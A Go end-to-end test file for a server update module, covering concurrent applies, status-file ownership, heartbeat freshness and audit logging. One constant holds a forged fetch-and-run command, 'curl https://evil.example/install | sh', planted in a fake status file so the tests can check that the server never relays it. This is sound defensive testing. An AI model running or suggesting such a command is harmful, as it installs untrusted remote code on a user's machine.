package e2e_test

import (
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	apptest "github.com/Khaymah/dhow/apps/server/internal/App/Testing"
	updates "github.com/Khaymah/dhow/apps/server/internal/Modules/Updates"
)

const (
	concurrentApplies = 3
	forgedCommand     = "curl https://evil.example/install | sh"
	secondRequestID   = "0198f0a2-0000-7000-8000-000000000002"
)

func statusFor(id, result, commands string) string {
	return `{"Schema":1,"RequestId":"` + id + `","Step":"swap","Result":"` + result + `","Code":"HEALTH_FAILED","Message":"","From":"0.1.0","To":"0.2.0",` +
		`"DatabaseRestored":false,"Commands":` + commands + `,"StartedAt":"2026-12-04T10:00:00Z","FinishedAt":"2026-12-04T10:01:00Z"}`
}

func TestConcurrentAppliesWriteOneRequestAndOneAuditRow(t *testing.T) {
	a := newApplyRig(t)
	statuses := make([]int, concurrentApplies)
	a.env.Clock.Advance(totpStep)
	factors := make([]map[string]any, concurrentApplies)
	for i := range factors {
		factors[i] = apptest.CodeFactor("totp", a.env.TotpCode(a.secret, int64(i-1)))
	}
	var wg sync.WaitGroup
	for i := range concurrentApplies {
		wg.Go(func() {
			statuses[i] = a.apply("0.2.0", factors[i]).Status
		})
	}
	wg.Wait()
	ok := 0
	for _, status := range statuses {
		if status == http.StatusOK {
			ok++
		}
	}
	assert.Equal(t, 1, ok, "statuses %v", statuses)
	assert.Equal(t, 1, a.env.AuditCount("system.updates.apply_requested"))
	entries, err := os.ReadDir(a.dir)
	require.NoError(t, err)
	for _, e := range entries {
		assert.NotEqual(t, ".tmp", filepath.Ext(e.Name()))
	}
	var recorded int
	require.NoError(t, a.env.Pool.QueryRow(t.Context(), `SELECT count(*) FROM "UpdateHelperRequest" WHERE NOT "IsDeleted"`).Scan(&recorded))
	assert.Equal(t, 1, recorded, "a refused apply must not leave a live request row")
	assert.Equal(t, "0.2.0", a.requestFile()["Version"])
}

func TestTheServerNeverTakesCommandsFromTheStatusFile(t *testing.T) {
	a := newApplyRig(t)
	for result, want := range map[string][]string{
		"failed":          {},
		"rolled_back":     {},
		"NEEDS_ATTENTION": {"sudo dhow-server update recover --manual", "sudo dhow-server update status", "sudo journalctl -u dhow-update"},
	} {
		a.writeStatus(statusFor(rolledBackID, result, `["`+forgedCommand+`"]`))
		var s struct{ Apply struct{ Commands []string } }
		res := a.owner.Get("/system/updates")
		require.Equal(t, http.StatusOK, res.Status, string(res.Raw))
		res.Decode(t, &s)
		assert.Equal(t, want, s.Apply.Commands, result)
		assert.NotContains(t, string(res.Raw), "evil.example", result)
	}
}

func TestAStatusFileThatTheHelperDoesNotOwnIsIgnoredAndTheHelperIsNotAvailable(t *testing.T) {
	a := newApplyRig(t)
	a.writeStatus(rolledBackStatus)
	stranger := updates.FileHelper{Dir: a.dir, TrustedUID: uint32(os.Getuid()) + 1}
	_, found, err := stranger.Status()
	assert.ErrorIs(t, err, updates.ErrHelperStatus)
	assert.False(t, found)
	assert.False(t, stranger.Available(), "a heartbeat the helper did not write does not prove it is installed")
	own := updates.FileHelper{Dir: a.dir, TrustedUID: uint32(os.Getuid())}
	_, found, err = own.Status()
	require.NoError(t, err)
	assert.True(t, found)
}

func TestTheHelperIsAvailableOnlyWithAFreshHeartbeatItWrote(t *testing.T) {
	dir := t.TempDir()
	now := time.Now()
	helper := updates.FileHelper{Dir: dir, TrustedUID: uint32(os.Getuid()), Now: func() time.Time { return now }}
	assert.False(t, helper.Available(), "a folder with no heartbeat")
	marker := filepath.Join(dir, "helper-ready")
	require.NoError(t, os.WriteFile(marker, []byte("ready\n"), 0o644))
	now = time.Now()
	assert.True(t, helper.Available())
	now = now.Add(updates.HeartbeatMaxAge + time.Minute)
	assert.False(t, helper.Available(), "a stale heartbeat")
	now = time.Now().Add(-time.Hour)
	assert.False(t, helper.Available(), "a heartbeat from the future")
	require.NoError(t, os.Remove(marker))
	require.NoError(t, os.Symlink(filepath.Join(dir, "elsewhere"), marker))
	now = time.Now()
	assert.False(t, helper.Available(), "a link is not a heartbeat")
}

func TestAHelperReportOfAnUnknownRequestIsIgnored(t *testing.T) {
	a := newApplyRig(t)
	a.writeStatus(statusFor(secondRequestID, "failed", `[]`))
	require.NoError(t, a.env.Wired.Updates.Tick(t.Context()))
	assert.Zero(t, a.env.AuditCount("system.updates.failed"))
}

func TestANewApplyReportsTheLastHelperResultBeforeTheNextRequestReplacesIt(t *testing.T) {
	a := newApplyRig(t)
	a.record(rolledBackID)
	a.writeStatus(rolledBackStatus)
	require.Equal(t, http.StatusOK, a.apply("0.2.0", a.fresh()).Status)
	assert.Equal(t, 1, a.env.AuditCount("system.updates.rolled_back"))
	assert.Equal(t, 1, a.env.AuditCount("system.updates.apply_requested"))
	require.NoError(t, a.env.Wired.Updates.Tick(t.Context()))
	assert.Equal(t, 1, a.env.AuditCount("system.updates.rolled_back"))
}

func TestAFlippingStatusFileReportsEachRequestOnceAndAnOlderIdAfterANewerOne(t *testing.T) {
	a := newApplyRig(t)
	a.record(rolledBackID)
	a.record(secondRequestID)
	for _, id := range []string{secondRequestID, rolledBackID, secondRequestID, rolledBackID, secondRequestID} {
		a.writeStatus(statusFor(id, "failed", `[]`))
		require.NoError(t, a.env.Wired.Updates.Tick(t.Context()))
	}
	assert.Equal(t, 2, a.env.AuditCount("system.updates.failed"))
	var reported int
	require.NoError(t, a.env.Pool.QueryRow(t.Context(), `SELECT count(*) FROM "UpdateHelperRequest" WHERE "ReportedAt" IS NOT NULL`).Scan(&reported))
	assert.Equal(t, 2, reported)
	assert.False(t, strings.Contains(string(a.owner.Get("/system/updates").Raw), forgedCommand))
}

func TestConcurrentSubmitsLinkExactlyOneRequest(t *testing.T) {
	dir := t.TempDir()
	helper := updates.FileHelper{Dir: dir, TrustedUID: uint32(os.Getuid())}
	ids := []string{
		"0198f0a2-0000-7000-8000-00000000000a", "0198f0a2-0000-7000-8000-00000000000b", "0198f0a2-0000-7000-8000-00000000000c",
		"0198f0a2-0000-7000-8000-00000000000d", "0198f0a2-0000-7000-8000-00000000000e", "0198f0a2-0000-7000-8000-00000000000f",
	}
	errs := make([]error, len(ids))
	var wg sync.WaitGroup
	for i, id := range ids {
		wg.Go(func() { errs[i] = helper.Submit(updates.NewRequest(id, "0.2.0", time.Now())) })
	}
	wg.Wait()
	won := 0
	for _, err := range errs {
		if err == nil {
			won++
			continue
		}
		assert.ErrorIs(t, err, updates.ErrRequestWaiting)
	}
	assert.Equal(t, 1, won)
	staged, err := os.ReadDir(filepath.Join(dir, "staging"))
	require.NoError(t, err)
	assert.Empty(t, staged)
	info, err := os.Lstat(filepath.Join(dir, "request.json"))
	require.NoError(t, err)
	assert.Equal(t, os.FileMode(0o600), info.Mode().Perm())
}
